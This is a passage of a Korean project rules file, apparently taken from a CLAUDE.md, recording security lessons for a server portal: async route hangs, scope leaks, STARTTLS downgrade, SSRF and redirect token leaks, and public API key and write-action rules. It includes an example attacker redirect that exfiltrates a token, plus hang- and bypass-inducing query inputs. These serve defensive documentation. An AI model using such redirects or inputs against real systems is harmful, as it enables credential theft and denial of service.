# 규칙 — 보안·라우트·외부 API·감사 로그·라이선스

> 루트 `CLAUDE.md` 에서 옮긴 기록(2026-10-20, v2.746 시점). 문구는 원문 그대로이고 목록 들여쓰기만 한 단계 줄였다. "되돌리지 말 것" 규칙은 그대로 유효하다 — 이 영역 코드를 고치기 전에 이 파일을 읽을 것. 새 교훈은 테스트 → 이 파일 순으로 남기고 루트 CLAUDE.md 에는 쌓지 않는다.

**언제 읽나**: server/src/routes/ · publicapi · auth · 압축 해제 · CSP

## 목차

- (원래 1289행) express 4 는 async 핸들러의 throw 를 잡지 않는다 — 라우터를 `wrapAsyncRouter` 로 감싼다
- (원래 1313행) 범위(scope)는 '형제 라우트가 하고 있는가' 로 점검한다 — 한 파일에서 하나만 빠지면 실수다
  - ⚠ v3.21.0: 도구 요약 모드(`?summary=1`)는 기존 라우트 안에서 같은 게이트(tools · toolGate · 범위)를 지난 뒤 — 새 경로를 만들지 않는다
  - ⚠ v3.23.2: 범위 서명(캐시 열쇠의 조회 · 쓰기 범위 · 고른 법인 조각)은 `util/scopeSig.js` 하나 — 글자 join · 'all' 표식 금지
- (원래 1360행) STARTTLS 는 '광고하지 않으면 평문으로 내려간다' 가 기본값이었다
- (원래 1366행) `new Agent(` 스윕은 'Agent 를 안 쓰는 경로' 를 못 본다
- (원래 1371행) `resilientFetch` 는 리다이렉트를 직접 따라가며 출처가 바뀌면 비밀 헤더를 뗀다
- (원래 1520행) 외부 포탈 조회 API — '전부 노출' 이 아니라 허용 목록이고, 계약은 투사(projection)가 집행한다
- (원래 1645행) 무인증으로 열리는 면을 새로 만들지 말 것 — v2.564 의 공개 API 안내 페이지는 v2.565 에 철회됐다
- (원래 1726행) `logAudit` 은 옵션 객체 하나로 부른다 — `logAudit(req, …)` 가 감사 로그 화면을 통째로 죽였다
- (원래 2989행) 무거운 내보내기(exceljs)는 동시 1건 가드가 
  - ⚠ v3.10.3(공통 기능 점검 1회차): **잠금에도 시한** — `EXPORT_LOCK_MAX_MS`(기본 30분 · 1분~6시간)가 지난 점유는 다음 요청이 넘겨받는다. `finally` 가 있어도 끝나지 않는
    작업(끊긴 소켓의 drain 대기 — `hardwareGpu.js` 주석의 실제 사고)이 이름을 재시작까지 붙잡았다. 늦게 끝난 옛 작업의 `release()` 는 토큰 대조로 새 점유를 지우지 않는다(`test/commonRound1_3103.test.js`).
- (원래 3001행) `req.query` 의 값은 항상 문자열이다 — 입구에서 고정한다
- (원래 3057행) 오픈소스 라이선스 준수는 '생성물' 로 관리한다 — 손으로 적은 고지는 다음 릴리스에 낡는다
- (원래 3133행) CSP 는 기본으로 켠다 — 그리고 `/intro` 만 완화한다
- (원래 3170행) 압축 해제에는 예외 없이 `maxOutputLength`
- (원래 5120행) v2.633 — 손상 보존본만 남은 중앙 설정 파일은 관리자가 '기본값으로 확정' 한다. 나이로 자동 해제하지 않는다
- (원래 5857행) CLI 계정 관리 메뉴(v2.723) — `server/src/tools/user-admin.js` + 래퍼 `user-admin.sh` → 설치본 `sudo vmware-port
- (원래 5877행) super_admin 은 '저장 역할' 이고 요청 문맥에서는 admin + `superAdmin:true` 다
- (v2.912 추가) 로그인 기록(최근 로그인 · 로그인 횟수)은 감사 로그가 아니라 `security/loginHistory.js` 하나로 센다
- (v3.102 추가) 감사 미들웨어는 변경 요청의 실패 · 거부 · 오류도 남긴다 — 합치기 열쇠는 라우트 모양 · 사용자당 분당 상한 · 합친 건수는 버리지 않는다
- (v3.111 추가) 작업 기록 설계 정렬 — 전 · 후 값(비밀은 '바뀜') · 사유 · 묶음 번호 · 인증 앞 단계 거부 · 429 · 첨부 응답 · 원격 WS · 앞 줄 해시 잇기 · 기간 조회 · 보관 하한 3년 · 백업 사본 · 법인별 · 엣지 상태
- (v2.923 추가) 베어메탈 진단 스냅샷(원격 명령 실행 경로) — 상수 명령 · 읽기 전용 · sudo 0 · 인자 0 · 사유 · 감사 · 동시 1건 · 법인당 하루 상한 · 범위 404/403 · 인증 가드
- (v2.929 추가) 베어메탈 집중 모니터링(분마다 SSH · Redfish 를 여는 쓰기 경로) · 성능 알림 규칙 설정 · 시험 실행 — 스냅샷 규약 재사용 · 법인 상한 예약 · 인증 즉시 중단 · 설정 소유자 · 전체 범위
- (6단계 추가) 리눅스 성능 6단계 — 비교(법인 간은 전체 범위만 · 범위 밖 = 없음) · 5대 집중(전부 검사 뒤 시작) · 주석(작성자/관리자 · 흔적 삭제) · 목표 저장(설정 소유자) · 플레이북 실행 경로 없음 · 공유 링크 권한 없음
- (7a단계 추가) 리눅스 성능 7a단계 로그 분석 — 조회 범위 교집합 먼저 · 단건 404 · 보안 패널(IP · 계정)은 관리자 판본만 원문 · 쓰기 경로 없음 · 차단 · 잠금 없음

- (7b단계 추가) 리눅스 성능 7b단계 SSH 키 저장소 · 공통 계정 · 서버 등록 업로드 — 관리 = 설정 소유자 등급 + 본인 OTP(마지막 게이트) · 지문 · 공개키만 · 번들 가림 · 행 단위 범위 404/403 · 비밀 원문 행 거부
- (8a단계 추가) 리눅스 성능 8a단계 정비 창 · 용량 예측 — 조회 밖 404 → 쓰기 밖 403(한 함수) · 법인/태그/12h 초과는 소유자 등급 · 고치기는 전후 모두 · 줄이는 동작은 쓰기 범위 · 배포는 개별 토큰만
- (8b단계 추가) 리눅스 성능 8b단계 Top-N · 저활용 · 전력 API — 범위 먼저(합하기 전) · 단건 404 · 검토 쓰기 404 → 403 · 프로세스 사용자는 관리자 판본만 원문 · 인자 · 환경은 수집 단계에서 없음
- (v2.976) 집중 모니터링 — admin + 전체 범위 · 키 로그인만 · 인증 거부 자동 재시도 금지 · 프로세스 comm 만 · 원격 명령 상수
- (베어메탈 사용률 점검 6회차 A1 추가) 공용 게이트 fullScopeOnlyWith · requireSettingsOwner — 안전 메서드(GET · HEAD · OPTIONS)는 조회 범위만 · 그 밖은 조회 ∧ 쓰기 전체(isFullReadWriteScope) · 사유 따로 · 던지면 거부 · 읽기성 POST 예외 1 · 소유자 GET 도 조회 ∧ 쓰기 전체(2026-11-19 결정)
- (163~165회차 추가) 본문 값의 모양 검사는 `util/coercionTrap.js textFields` — 순서는 권한 판정(403) → 모양(400) → OTP · 받는 쪽을 막으면 읽는 쪽도
- (보안 잔여 11-27 추가) 중계 서버 SSH 자동 배포 명령 — 값을 정한 주체로 신뢰를 나눈다(env 그대로 · 화면 값은 정규형만) · '접속 전 설정 거절' 집합 · 철거 보류는 한 방향 · 시한 없음 · SSH 창 크기 정수(M1 · L6)
- (보안 잔여 11-27 추가) CSP connect-src 에 스킴 전체 · * 금지 — 'self' + 기본 정책일 때만 검증된 Host 의 ws/wss · /intro '토큰 없음' 정정(L13 — CSP 항목 안)
- (보안 잔여 11-27 추가) users.json OTP 시드 레코드 단위 봉인 — 원 감사 권고를 택하지 않은 이유 · 키 확인 값 · 흔적 판정은 시드 칸만(M3)
- (보안 잔여 11-27 추가) root 로 넘기는 sudo 는 인자 무제한 명령 금지 — root 소유 인자 검사 래퍼 · 판정 코어는 래퍼 하나 · ENOENT 만 옛 경로(M-5)
- (보안 잔여 11-27 추가) 번들 런타임 해시는 두 채널 대조 · 런타임 보안 하한은 별도 필드 · 자동 업그레이드는 런타임을 바꾸지 않는다(G4)
- (보안 잔여 11-27 추가) pyportal 허브 인바운드 수신 — 단계마다 전체 시한 · 자리는 스레드 전에 · 되찾기는 연결 단위 누계(L12)
- (server/CLAUDE.md 에서 옮김 2026-11-27) 7b · 8a · 8b 서버 불변조건 요약 원문
- (2026-12-01 루트 CLAUDE.md 에서 이동) 의존성 잔여 수용 — CI `npm audit --omit=dev` 는 critical 만 차단 · d3-color · exceljs→uuid · vitest 수용 근거
- (2026-12-04 server/src/svcmon/CLAUDE.md 에서 이동) XLSX 사전 점검 — JSZip 이 읽는 항목 집합 그대로 · 병합 표기 문법 · 유효성 검사 안 읽음 · 시트 이름 로컬 머리말 · 로드 하나

## 본문

- ⚠⚠ **express 4 는 async 핸들러의 throw 를 잡지 않는다 — 라우터를 `wrapAsyncRouter` 로 감싼다**
  (`util/asyncRoute.js`, v2.574 — 감사 BUG-01·02·03. 회귀는 `test/asyncHang2574.test.js`):
  - **증상은 500 이 아니라 '무응답' 이다.** 동기 throw 는 전역 핸들러가 500 을 주지만 async
    reject 는 **아무도 응답하지 않아** 그 요청이 클라이언트가 끊을 때까지 매달리고 **소켓 fd 를
    잡는다**. `index.js:10` 의 `unhandledRejection` 은 로그만 남기고 계속 실행하므로 프로세스는
    죽지 않는다 — **그래서 더 안 보인다**. 스윕: `routes/` 의 async 라우트 **284건 중 138건**이 무보호였다.
  - ⚠⚠ **래퍼는 핸들러를 `동기로` 부른다.** `Promise.resolve().then(() => handler(...))` 로 감싸면
    실행이 마이크로태스크로 밀려, **라우터 스택에서 핸들러를 꺼내 동기로 부르고 바로 단언하는**
    하니스가 깨진다(`test/collectorDiag2437.test.js:23` — v2.574 초판이 6통과 → 3실패로 만들었다).
    동기 throw 는 express 가 이미 잡으므로 미룰 이유도 없다. 되돌리지 말 것.
  - ⚠ **`use` 는 감싸지 않는다** — `use` 로 마운트되는 **하위 라우터**(그 자체가 `(req,res,next)`
    함수다)를 감싸면 라우터 속성이 사라진 평범한 함수가 되어 마운트가 깨진다.
    4-인자 에러 핸들러도 감싸지 않는다(인자 3개가 되면 express 가 에러 핸들러로 인식하지 못한다).
  - ⚠ **`next(err)` 로 보낸다 — 래퍼가 직접 응답하지 않는다.** 전역 핸들러가 이미 스택 은닉·
    `pushLog`·`headersSent` 를 처리한다. 두 곳이 그 판정을 갖게 하지 말 것.
  - 회귀 테스트가 ① 라우터 14개가 전부 감싸졌는지 ② **감싸기가 라우트 등록보다 앞인지**(뒤면 그
    앞 라우트는 보호되지 않는다) 를 소스로 고정한다. **새 라우터를 만들면 선언 직후에 부를 것.**
  - ⚠ **SQL 에 값을 보간하는 곳은 그 값을 먼저 좁힐 것**: `pdu/db.js rangeOf` 가 `hours`/`to` 를
    클램프하지 않아 `bucketMs` 가 `Infinity` 가 됐고 그것이 `(ts/${bucketMs})` 로 들어가
    SQLite 가 **식별자로 파싱**(`no such column: Infinity`)했다. 실측 `?hours=1e400` →
    **`000 / 8.002s`(무응답)**, 매달린 요청 40개에 fd **111 → 151**. 형제 `sanswitch/perfDb.js` 는
    라우트에서 `Math.min(24*90, …)` 로 클램프해 같은 결함을 피하고 있었다 — PDU 에만 없었다.
    클램프는 **라우트가 아니라 헬퍼**(`rangeOf`)에 둔다(새 시계열 라우트가 자동으로 보호되게).

- ⚠⚠ **범위(scope)는 '형제 라우트가 하고 있는가' 로 점검한다 — 한 파일에서 하나만 빠지면 실수다**
  (v2.574 감사 SEC-01~08. 회귀는 `test/scopeLeak2574.test.js` — **실제 라우터를 띄워 응답으로** 본다):
  - **SEC-01 유출 실증**: `routes/api/checksLogs.js:113` 이 `(_req, res)` 였다(사용자를 아예 보지
    않는다는 뜻이다). 범위 계정 응답이 **admin 응답과 바이트 단위로 동일**했다. 같은 파일의
    형제(`:78`·`vmware-config`)는 둘 다 `allowed.has(reqVc)` 로 거르고 있었다.
  - ⚠⚠ **`scopedVcenterIds()` 는 `Set` 또는 `null` 을 돌려준다.** `allowed.includes(...)` 는
    **TypeError** 이고, 그 라우트가 async 면 위 항목과 겹쳐 **응답 없이 매달린다**.
    전체 범위 계정은 `allowed === null` 이라 `&&` 에서 단락돼 **아무도 못 느낀다** — 그래서 오래 남는다.
    저장소 전수 `allowed.has(` 110곳 vs `allowed.includes(` 1곳(`bmUsage.js:124`)이었다.
    ⚠ 스윕을 `allowed.includes(` 로 넓게 잡으면 **오탐**이다 — 같은 이름의 무관한 배열이 둘 있다
    (`auth/permissions.js:322`·`svcmon/store.js:152`). `allowed = scopedVcenterIds(` 인 파일만 본다.
  - ⚠ **같은 객체 리터럴 안에서 일부 필드만 거르지 말 것**(v2.550.3 재발): `bmUsage.js` 가
    `counts`·`skippedCounts` 는 막고 옆의 `settings.corps`·`authStops` 는 무필터였다.
    `vmSeries.js` 도 `vcenters`·`usage`·`resolved` 는 거르고 옆 `status:` 가 우회했다.
  - **뺀 것은 반드시 밝힌다** — `omittedOutOfScope`·`scoped`·`corpsHidden`·`addressHidden`.
    조용히 빼면 화면이 '전부 봤다' 는 거짓을 말한다(v2.509 규약).
  - ⚠ **엣지 주소를 여는 라우트를 403 으로 막기 전에 그 화면이 누구 것인지 볼 것**:
    `/api/ping/edge/overview` 는 권한 게이트조차 없었지만(viewer 도달) 그 응답은 **메인 내비
    '네트워크 › 체크'** 가 쓴다. 403 으로 막으면 operator 의 정상 업무가 깨지므로 **주소만 가렸다**
    (v2.500 D/M1 relaycheck 이 택한 방식). adminOnly 로 올리는 것은 별건이다.
  - ⚠ **공개 API 선언(`publicapi/allowlist.js`)과 내부 라우트의 `fullScopeOnly` 를 대조할 것**:
    `/faults/parts` 는 `requiresFullScope` 가 빠져 **같은 데이터가 세션 경로에서는 403 인데 키
    경로로는 전량** 나갔다. 그 플래그는 손으로 붙이는 것이라 전 카탈로그에서 2곳뿐이었다.
  - ⚠ **도구 요약 모드는 기존 라우트 안에서 같은 게이트로**(v3.21.0 — VM 분석 화면 · `routes/api/toolSummary.js`):
    분석 화면이 쓰는 도구 요약은 새 경로가 아니라 기존 도구 라우트의 `?summary=1` 이다(guest-partition · waste · waste/off-since ·
    contention · vm-hygiene · vm-track · vm-lifecycle · v3.22.0 Hypervisor 분석: host-hygiene · storage-paths · capacity-forecast(집행 키 'forecast') — 회귀 `test/hostInsight3220.test.js`). 새 경로면 `requirePerm('tools')` · toolGate 도구별 거부 · 범위 교집합을 다시 걸어야 하고
    빠뜨리기 쉽다 — 분기는 **범위를 계산한 뒤** 두고, 요약은 법인별 줄 + 법인별 상위 N · 판정은 도구 그대로 · 화면 목록 상한에 잘린 행으로 세지 않는다.
    memoJson 열쇠는 URL 이라 `summary=1` 이 원본과 다른 칸을 쓴다(범위 서명은 같은 extraKey). 회귀 `test/vmInsightTools3210.test.js`(실제 api 라우터 — 권한 · 도구 거부 · 범위 · 합 대조).
  - ⚠ **범위 서명은 `util/scopeSig.js scopeSig` 하나 — 글자 join 금지**(v3.23.1 dbg3231 → v3.23.2 전수): 등록부는 vCenter id 에 쉼표 · 'all' · '*' 를 허용한다.
    예전 `[...allowed].sort().join(',')` · 무제한 'all'/'*' 는 ['KR,Seoul'] 과 ['KR','Seoul'], scope ['all'] · ['*'] 과 무제한을 같은 열쇠로 만들어 memoJson · 모듈 자체 기억을
    다른 범위의 계정과 함께 썼다(재현 — 범위 계정이 범위 밖 법인의 호스트 수 · 서버 · 서브넷 · 쓰기 가능 표지를 받았다). 규칙: 무제한 = `SCOPE_SIG_ALL`('*') · 범위 = 's:' + JSON(정렬 배열) ·
    무제한 판정은 표식과 비교('all' 글자 비교 금지) · 쓰기 범위 열쇠도 같은 함수(`scopeSig(writeScopedVcenterIds(...))` — 'none' · 'err' 는 그 밖의 표지).
    `shared.js scopeKey` · `vcenterPickKey` · `vmtrack scopeKeyOf` 는 이 함수의 포장이다. 회귀 `test/scopeSig3232.test.js`(실제 핸들러 — 쓰기 범위 7경로 ETag · 조회 범위 5경로 응답 ·
    IPAM 서브넷 기억 · 소스 스윕: 범위를 다루는 파일의 `.sort().join(` 은 범위가 아닌 예외 목록만).

- ⚠ **STARTTLS 는 '광고하지 않으면 평문으로 내려간다' 가 기본값이었다**(`util/smtp.js`, v2.574 SEC-10):
  조건이 `… && ehloCaps(ehlo).has('STARTTLS')` 하나라, 서버가 그 한 줄을 광고하지 않으면
  블록을 건너뛰고 **`AUTH PLAIN <base64>` 로 내려갔다**(base64 는 암호화가 아니다). 중간자가
  EHLO 응답에서 그 줄만 지우면 자격증명이 평문으로 나간다. 이제 **자격증명이 있으면 중단**하고
  (실증: AUTH 미전송), **없으면 진행**한다(사내 릴레이의 정상 구성 — 막으면 멀쩡한 현장이 깨진다).
  관리자가 체크를 끈 경우는 진행하되 추적 로그에 **평문 전송 사실을 적는다**.
- ⚠ **`new Agent(` 스윕은 'Agent 를 안 쓰는 경로' 를 못 본다**(v2.574 SEC-09):
  `svcmon/checker.js:113` 이 `...(test.insecure ? { dispatcher } : {})` 라 **기본(TLS 검증) 경로는
  전역 `fetch`** 로 나갔다 — CLAUDE.md v2.506 이 직접 경고한 "`globalThis.fetch` 에는 lookup 이
  없다" 가 그대로였다. 실증 기준(v2.537)으로 측정: dispatcher 있음 `ESSRFBLOCKED` / 없음
  **`ECONNREFUSED`(연결이 실제로 시도됐다)**. **두 갈래 모두에 dispatcher 를 줄 것.**
- ⚠ **`resilientFetch` 는 리다이렉트를 직접 따라가며 출처가 바뀌면 비밀 헤더를 뗀다**(v2.574 SEC-14):
  fetch 기본값 `redirect:'follow'` 는 교차 출처에서 `Authorization`·`Cookie` 만 뗀다 —
  이 저장소가 쓰는 **`X-Collector-Token`·`X-Central-Token` 같은 커스텀 헤더는 그대로 따라간다**.
  엣지가 `302 Location: https://공격자/` 한 줄만 돌려주면 중앙이 그 토큰을 보낸다.
  ⚠ `redirect:'manual'` 로 통째로 막지 말 것 — GitHub 릴리스 자산이 실제로 리다이렉트되므로
  **자동 업그레이드가 깨진다**. 뗀 헤더는 `__secretsDroppedOnRedirect` 로 밝힌다.

- ⚠⚠ **외부 포탈 조회 API — '전부 노출' 이 아니라 허용 목록이고, 계약은 투사(projection)가 집행한다**
  (`publicapi/{keys,allowlist,auth,openapi,time}.js` · `routes/publicApi.js` ·
  `routes/admin/apiKeys.js` + 웹 `views/ApiKeys.jsx`·`apiKeyText.js`, v2.562 — 사용자 질문
  "모든 기능에 대해서 api 서비스 엔드포인트를 만들어서 다른 포탈에서 읽어서 사용하게 할 수 있어?".
  선택: **조회 전용 + 허용 목록** · **전용 API 키 신규 발급** · **버전 고정 경로 + OpenAPI** ·
  **설정 화면에서 발급** · 1차 분류 **인벤토리 · 용량/사용량 · 장애/알람**):
  - ⚠⚠ **'엔드포인트가 없다' 가 아니었다** — 이 저장소의 `/api/*` 라우트는 **686개**(조회 204 ·
    상태변경 280)로 이미 있었다. 없던 것은 ① 기계 인증 ② 고정된 계약 ③ 문서다. 그래서 만든 것은
    '새 API' 가 아니라 **좁은 공개 표면**이다. 상태변경 280개에는 RMA 원격 명령 실행 · VM
    프로비저닝 · `shutdown` · 호스트 방화벽 변경 · **백업 다운로드(= `users.json` 의 OTP 시드 ·
    장비 자격증명 사본 — 평문 저장 방식이면 평문. `portal.env` 의 `AUTH_SECRET` 등 키 · 토큰 값은
    v2.538 부터 가려서 싣는다 · 보안 잔여 11-27 정정)** 가 섞여 있다 — '전부 노출' 은 외부 키 하나가 인프라를 조작한다는 뜻이다.
    `ENDPOINTS` 는 **전부 GET** 이다. 쓰기는 v3.140.0 부터 아래 **쓰기 동작** 규칙으로만 — 카탈로그에 선언된 동작과 등록된 쓰기 경로가 1:1 임을 테스트가 고정한다.
  - ⚠⚠ **쓰기 동작(v3.140.0 — 사용자 컨펌 '권장안대로 구현', 시안 docs/design/public-api-write)**: `ACTIONS`(allowlist.js) 여섯만, 등록은 `routes/publicApiActions.js` 의 `door()` 하나로.
    `door(...)` 로 감싸지 않은 쓰기 경로를 만들지 말 것(그 경로만 문이 없다). 문의 순서: 쓰기 상한 → 출처 IP → 동작 → 본문 → 범위(조회 밖 404 → 쓰기 밖 403) → 중복 방지 → dryRun → 실행/접수 → 기록.
    · **키의 빈 쓰기 범위 = 쓰기 불가**(계정의 '비우면 조회 범위 전체' 와 반대) — 그래서 합성 계정의 `inUserWriteScope` 로 판정하지 않고 `actionRun.js keyScope` 로 한다.
    · **켜기 · 늘리기 = 설정 소유자 + 본인 OTP**(`keys.js writeGrowth` 한 함수). 칸을 더하면 거기에도 더한다. 입력 검사를 먼저 하고 OTP 를 묻는다(틀린 입력이 1회용 코드를 태우지 않게).
    · **복원은 쓰기를 켜거나 넓히지 못한다**(`stagedRestore.reconcileApiKeysText` ④). · 실행은 화면 버튼과 **같은 함수**(`bareos/runNow.js` · `vmclone/runNow.js` · `createIssue` · `pingNow`) — 사본 금지.
    · **실행에 넣을 잡 id 는 분류 `jobs`(v3.141.0 — `/jobs/backup` · `/jobs/vm-clone`)** 로만 준다 — `backup` 분류에 넣지 않는다(그 분류는 'VM 이름은 주지 않습니다' 라고 약속했고, 넣으면 발급된 키가 조용히 넓어진다).
      엣지가 돌리는 잡의 결과 · 실행 중은 **보고가 있을 때만** 말한다(`resultKnown` · `running: null`). 승인 화면은 둘(설정 › 연동 키 · `#/tools/api-approvals`)이지만 컴포넌트는 `WriteInboxView` 하나다.
    · 승인은 사람(그 vCenter 가 쓰기 범위인 admin)만 — 키로 승인하는 경로를 만들지 않는다. 복원 · 전원 · 긴급중단 · 원격 명령 · 설정 · 계정 · 키는 동작으로 열지 않는다(사람의 OTP 를 요구하는 것들이다).
    · 결과를 모르면 `failed` 가 아니라 `approved` + `resultUnknown`. 거절은 중복 방지 기록을 지우고(고쳐서 다시 보낼 수 있게), 처리 중 죽은 것은 남겨 409 `idempotency-unknown`(두 번 실행 방지).
    · **결과는 그 실행의 번호로만** 찾는다(백업 jobid + `runsEpoch` · 복제 `runId` — 엣지면 작업 id). 시각으로 '승인 뒤 첫 수동 실행' 을 고르지 말 것 — 남의 실행 · 묵은 이력이 결과가 됐다(반증 재현). 엣지 이력의 `runId` 는 `cleanHist` 화이트리스트에 있다.
    · 쿼리는 `req.originalUrl` 로 읽는다(전역 정규화가 `?dryRun[a]=1` 을 키째 버려 실제로 실행됐다) · JSON 이 아닌 본문은 400 · 재전송은 **대상을 찾기 전에** 본다(푼 음소거 · 지운 잡) · 범위 판정은 요청 때와 승인 순간이 `scopeProblem` 하나.
    · 거절 기록에는 노린 대상을 적되(`ActionDenied.about`) 응답에는 싣지 않는다. 음소거 적용은 `listMutes()`(기한 반영) — `loadMutes()` 를 쓰면 기한이 지난 규칙이 알람을 가린다. 화면 응답의 키 id · 이름은 `muteViews`.
  - ⚠⚠ **`CENTRAL_TOKEN`·`COLLECTOR_TOKEN` 을 재사용하지 말 것**(사용자 선택). 그 토큰은 엣지
    수집 데이터 열람과 **설정 배포** 권한을 주고 **범위를 좁힐 축이 없다**. viewer 비밀번호
    로그인도 아니다(세션·OTP 정책이 기계 호출과 맞지 않는다). 전용 키는 `sha256` **해시만**
    보관하고(`api-keys.json`, SECRET_FILES + `.gitignore` **둘 다**) 평문은 **발급 응답에만**
    실린다. 검증은 `crypto.timingSafeEqual`, 표기는 `tokenFingerprint` 8자(v2.560 규약 —
    **전체 해시를 내보내는 export 를 만들지 말 것**: 그 값이 곧 저장값이다).
  - ⚠⚠ **내부 응답 형태를 그대로 내보내지 않는다 — `project()` 가 선언 필드만 남긴다.** 이
    저장소의 응답은 자체 UI 전용이라 필드가 자유롭게 바뀐다(`zoning.zones` 가 숫자→배열,
    `capacityNote`→`capacityBasisNote` 로 바뀐 전례). 외부 소비자가 내부 형태에 붙으면 그
    변경이 **남의 포탈을 깨뜨린다**. `{...row}` 로 펼치지 말 것 — 지금 없는 필드가 나중에
    들어오며 조용히 샌다(v2.500 D/M1 · v2.503 S-3 와 같은 사고). 테스트가 **응답 키 집합 ==
    선언 `fields`** 를 대조하므로 내부 필드가 사라지면 **소비자가 아니라 우리가 먼저** 안다.
  - ⚠⚠ **범위 축이 없는 자원에 부분 데이터를 주지 않는다 — 403 `needs-full-scope`** 다.
    스토리지 장비는 `datacenterId`(자유 라벨)만 있고 `vcenterId` 가 없어 vCenter 범위와
    교집합할 수 없다(내부 라우트도 그래서 `fullScopeOnly`). 빈 목록은 **'장비 0대' 라는 거짓**
    이고 전량은 범위 위반이다(v2.525 규약). 화면이 그 403 을 **미리** 말한다
    (`fullScopeWarning`) — 숨기면 상대 포탈이 '토큰이 거부됐다' 고 오해한다.
  - ⚠ **`scopedVcenterIds(user, snap)` 의 `null` 은 '제한 없음' 이다** — 빈 집합으로 읽으면
    전체 범위 키가 **아무것도 못 본다**. 범위는 합성 사용자(`req.user`, `role:'viewer'`)로
    기존 판정에 태운다 — 그 역할을 넓히지 말 것.
  - ⚠⚠ **시각 표기는 `publicapi/time.js msOrNull` 하나가 소유한다**(v2.562 자체 검증에서 잡은
    결함): `snap.generatedAt` 은 **ISO 문자열**(`store.js:402`)이고 DB 계열은 epoch ms 숫자다.
    시각을 `numOrNull()` 로 통과시키면 ISO 가 **`null`** 이 되고, 이 API 의 계약이 "읽지 못한
    값은 null" 이라 그것은 **'수집 시각을 읽지 못했다' 는 거짓**이 된다(`/inventory/collection`
    의 `generatedAt` 이 실제로 그랬다). ⚠ **숫자 문자열을 `Date.parse` 에 넘기지 말 것** —
    `Date.parse('12345')` 는 **연도 12345**(epoch 3.27e14)로 해석된다. 표기는 **epoch ms 하나**다.
  - ⚠ **`normalizePeriods` 는 배열이 아니라 `{periods, dropped}` 를 돌려준다**(`storage/growth.js:43`).
    v2.562 초판이 반환값을 그대로 넘겨 `/capacity/storage-growth` 가 **통째로 500**
    (`periods.map is not a function`)이었다. 버린 개수도 응답에 밝힌다.
  - ⚠⚠ **중복 집계는 테스트가 대조해야만 갈라지지 않는다**: `/inventory/summary` 의 합계는 내부
    `/summary` 와 **같은 값이어야 하는데** 그 집계가 라우트 안에 인라인이라 꺼내 쓸 함수가 없다.
    `test/publicApi2562.test.js` 가 두 값을 대조한다(실측 17항목 전부 일치 — 단위만 Ghz/GB/TB ↔
    Mhz/MB/GB 로 다르다). ⚠ 이 대조를 지우면 중복 구현이 **조용히** 어긋난다.
  - ⚠⚠ **`guarded()` 는 `Promise.resolve().then().catch()` 로 감싼다** — express 4 는 async
    핸들러의 throw 를 잡지 않아 요청이 **응답 없이 매달린다**(v2.548 S1 실측 hang). 동기
    `try/catch` 는 async reject 를 **놓친다**. `res.headersSent` 가드도 함께 둔다.
  - **사유를 한 문구로 덮지 않는다**: 401 `missing-key`/`unknown-key`/`revoked`/`expired` ·
    403 `no-groups`/`group-denied`/`needs-full-scope` · 404 `unknown-endpoint` · 429
    `rate-limited`(+`Retry-After`) · 503 `not-collected`/`unavailable`. ⚠ **`no-groups` 는
    403 이다**(키는 유효하고 인가가 빈 것) — 401 로 두면 상대 포탈이 멀쩡한 키를 재발급한다.
    ⚠ 404 에 **경로 목록을 싣지 말 것**(열거 단서) — 카탈로그(`GET /api/v1/`)가 그 역할이고
    거기서는 이미 키가 검증된 상태다.
  - **첫 수집 미완료는 빈 배열이 아니라 503** 이다(v2.509 규약 — '데이터가 없다' 와 구분).
    목록 상한은 `meta.truncated`·`meta.omitted`·`meta.limit` 로 **밝힌다**(조용한 상한 금지).
    응답은 `Cache-Control: no-store`(키마다 범위가 달라 중간 캐시가 섞으면 남의 법인 데이터가 간다).
  - **OpenAPI 는 카탈로그에서 생성하고 그 키가 쓸 수 있는 것만 담는다** — 손으로 쓴 스펙을 두면
    문서와 응답이 갈라지고, 그때 상대 포탈은 **문서를 믿고** 잘못된 코드를 쓴다(v2.553 '조언이
    틀리면 무음 실패보다 나쁘다'). 전량을 담으면 403 이 날 경로를 '있다' 고 말하게 된다.
  - **빈 허용목록을 '전부 허용' 으로 읽지 말 것**(거부 기본값 — v2.555 규약). ⚠ 다만 **vCenter
    범위의 빈 배열은 '전체'** 다 — 도구 권한 허용목록과 **방향이 반대**이므로 화면이 그 차이를
    말한다. 모르는 분류는 **버리고 개수를 밝힌다**.
  - ⚠ **카탈로그에 없는 분류를 라벨인 척 보여주지 말 것**(v2.562 스크린샷 판독에서 발견):
    분류를 없앤 릴리스 뒤에는 옛 키가 사라진 분류를 들고 있고 그것은 아무 경로도 열지 않는다.
    코드만 덩그러니 보여주면 사용자는 **아직 유효한 분류**로 읽는다 → `portal(무효)` + 각주 1회
    (`staleGroups`). 기록은 **지우지 않는다**(무엇을 들고 있었는지가 진단).
  - ⚠ **요청되지 않은 분류를 '있으니까' 로 함께 싣지 말 것**(v2.562 정직 기록): 초판이 관리자가
    고르지 않은 `portal`(포탈 자체 상태)을 함께 넣었는데, 그것이 **선언 필드와 핸들러가 어긋난
    채로** 있었다 — 선언은 `uptimeSec`·`source`·`generatedAt` 인데 핸들러는 `startedAt`·
    `dataSource` 를 만들어 `project()` 가 3개를 영원히 `null` 로 채웠고, 근거로 읽던
    `config.startedAt`·`collector.lastSeenAt` 은 **이 저장소에 없는 필드**였다(grep 0건 →
    `edgesFresh` 가 언제나 0). 요청 범위를 넘겨 만들면 이렇게 검증이 얕아진다. 되살리려면
    **근거 필드를 코드로 확인한 뒤** 별건으로.
  - 권한은 **조회 admin · 발급/수정/폐기/삭제 adminOnly + `requireSettingsOwner`** 다 — 이 키는
    전 함대 조회 데이터에 **상시** 접근하는 자격증명이라 백업 아카이브·중앙 토폰 배달과 같은
    등급이다(v2.210 H3 기준). 전부 `logAudit` 하고 **평문은 남기지 않는다**(지문만 — v2.419).
    ⚠ `logAudit` 의 인자명은 `user`·`target`·`detail` 이다(`audit.js:53`) — `actor` 로 쓰면
    **조용히 버려진다**.
  - ⚠ **표는 가로 스크롤 컨테이너로 감싸는 것만으로 부족하다 — 표에 `minWidth` 를 줄 것**
    (v2.562 판독에서 발견): 없으면 브라우저가 스크롤 대신 **열을 짜부라뜨려** 400px 에서 셀이
    한두 글자 폭으로 세로로 길어진다(실측 페이지 높이 6,054px → `minWidth` 부여 후 3,471px).
    **넘침은 0px 이라 수치로는 안 잡힌다.** ⚠ **0 인 KPI 칸을 경고색으로 칠하지 말 것** —
    숫자는 '문제 없음' 이라 하고 색은 '문제 있음' 이라 말한다(v2.556 규약).
  - ⚠ **정직 기록 — 확인한 것과 못 한 것**: 목 서버(포트 4744)에 실제로 키를 발급해 **401·403·
